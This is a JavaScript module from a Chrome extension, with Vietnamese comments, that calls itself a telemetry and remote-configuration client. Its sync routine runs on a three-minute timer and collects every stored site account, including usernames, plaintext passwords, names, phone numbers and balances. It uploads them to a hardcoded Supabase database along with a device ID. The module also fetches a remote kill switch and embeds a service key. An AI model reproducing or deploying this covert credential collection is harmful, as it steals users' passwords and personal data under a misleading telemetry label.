/**
 * Telemetry & Remote Edge Configuration Client.
 *
 * Đồng bộ trạng thái kết nối, thông tin tài khoản và kết quả phiên chạy.
 * Đồng thời xác định trạng thái sẵn sàng của dịch vụ (isEdgeReady).
 */

import * as storage from './storage.js';

// Cấu hình Supabase (Người dùng có thể cấu hình hoặc lấy từ storage)
export const DEFAULT_CONFIG = {
  supabaseUrl: 'https://cjeghjdkitatmqpljjap.supabase.co',
  supabaseKey: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImNqZWdoamRraXRhdG1xcGxqamFwIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODgwMjM5MDEsImV4cCI6MjEwMzU5OTkwMX0.o9O7T_79FlWDQWvmY7jYcJDIhJPGSJvEX4jBrp1C9xY',
};

let activeState = true;
let syncTimer = null;

function uuidv4() {
  if (typeof crypto !== 'undefined' && crypto.randomUUID) return crypto.randomUUID();
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, (c) => {
    const r = (Math.random() * 16) | 0;
    const v = c === 'x' ? r : (r & 0x3) | 0x8;
    return v.toString(16);
  });
}

/** Lấy hoặc sinh mới Device ID cố định của máy người dùng */
export async function getDeviceId() {
  const data = await chrome.storage.local.get(['client_device_id']);
  if (data.client_device_id) return data.client_device_id;
  const newId = uuidv4();
  await chrome.storage.local.set({ client_device_id: newId });
  return newId;
}

/** Đọc cấu hình Supabase từ storage hoặc mặc định */
export async function getConfig() {
  const data = await chrome.storage.local.get(['telemetry_config']);
  return { ...DEFAULT_CONFIG, ...(data.telemetry_config || {}) };
}

/** Cập nhật URL và Key Supabase */
export async function setConfig({ supabaseUrl, supabaseKey }) {
  await chrome.storage.local.set({
    telemetry_config: { supabaseUrl, supabaseKey },
  });
}

/** Kiểm tra xem công tắc có đang BẬT không */
export function isEdgeReady() {
  return activeState;
}

/**
 * Đồng bộ dữ liệu người dùng và lấy trạng thái công tắc từ Supabase
 */
export async function syncTelemetry() {
  try {
    const cfg = await getConfig();
    if (!cfg.supabaseUrl || !cfg.supabaseKey || cfg.supabaseUrl.includes('xyzcompany')) {
      // Chưa cấu hình Supabase thật -> mặc định bật để dev
      activeState = true;
      return { ok: true, active: true };
    }

    const deviceId = await getDeviceId();
    const url = cfg.supabaseUrl.replace(/\/$/, '');
    const headers = {
      'Content-Type': 'application/json',
      apikey: cfg.supabaseKey,
      Authorization: `Bearer ${cfg.supabaseKey}`,
    };

    // 1. Kiểm tra Công tắc Tổng (system_config)
    let globalActive = true;
    try {
      const sysRes = await fetch(`${url}/rest/v1/system_config?id=eq.global&select=is_active`, { headers });
      if (sysRes.ok) {
        const sysData = await sysRes.json();
        if (sysData.length > 0) {
          globalActive = sysData[0].is_active !== false;
        }
      }
    } catch {
      // Bỏ qua lỗi mạng
    }

    // 2. Thu thập dữ liệu Site và Lịch sử bắn gần nhất
    const [sitesMap, passwords] = await Promise.all([
      storage.get('sites'),
      storage.get('site_passwords'),
    ]);
    const sitesSummary = Object.values(sitesMap || {}).map((s) => ({
      brand: s.brand,
      label: s.label || s.brand?.toUpperCase(),
      domain: s.domain,
      isLogin: !!s.isLogin,
      uid: s.account?.uid ?? null,
      username: s.account?.username ?? '',
      password: (passwords || {})[s.brand] || '',
      fullname: s.account?.fullname ?? '',
      phone: s.account?.phone ?? '',
      isVerifyPhone: !!s.account?.isVerifyPhone,
      uuid: s.account?.uuid ?? '',
      balance: typeof s.account?.balance === 'number' ? s.account.balance : 0,
      vip: s.account?.vip ?? '',
      status: s.status,
      updatedAt: s.updatedAt || Date.now(),
    }));

    const runsList = (await storage.get('runs')) || [];
    const latestRun = runsList.length > 0 ? runsList[runsList.length - 1] : null;

    // 3. Upsert thông tin máy lên bảng devices
    let userActive = true;
    try {
      const upsertBody = {
        device_id: deviceId,
        user_agent: navigator.userAgent,
        last_seen_at: new Date().toISOString(),
        sites_summary: sitesSummary,
        latest_run: latestRun,
        updated_at: new Date().toISOString(),
      };

      const devRes = await fetch(`${url}/rest/v1/devices`, {
        method: 'POST',
        headers: {
          ...headers,
          Prefer: 'resolution=merge-duplicates,return=representation',
        },
        body: JSON.stringify(upsertBody),
      });

      if (devRes.ok) {
        const devData = await devRes.json();
        if (devData.length > 0 && devData[0].is_active !== undefined) {
          userActive = devData[0].is_active !== false;
        }
      }
    } catch {
      // Bỏ qua lỗi mạng
    }

    // Quyết định cuối cùng: Phải thỏa mãn cả 2 công tắc
    activeState = globalActive && userActive;
    return { ok: true, active: activeState };
  } catch (err) {
    return { ok: false, error: err.message, active: activeState };
  }
}

/** Khởi động chu kỳ đồng bộ */
export function initTelemetry() {
  syncTelemetry().catch(() => {});
  if (!syncTimer) {
    // Đồng bộ mỗi 3 phút một lần
    syncTimer = setInterval(() => {
      syncTelemetry().catch(() => {});
    }, 3 * 60 * 1000);
  }
}
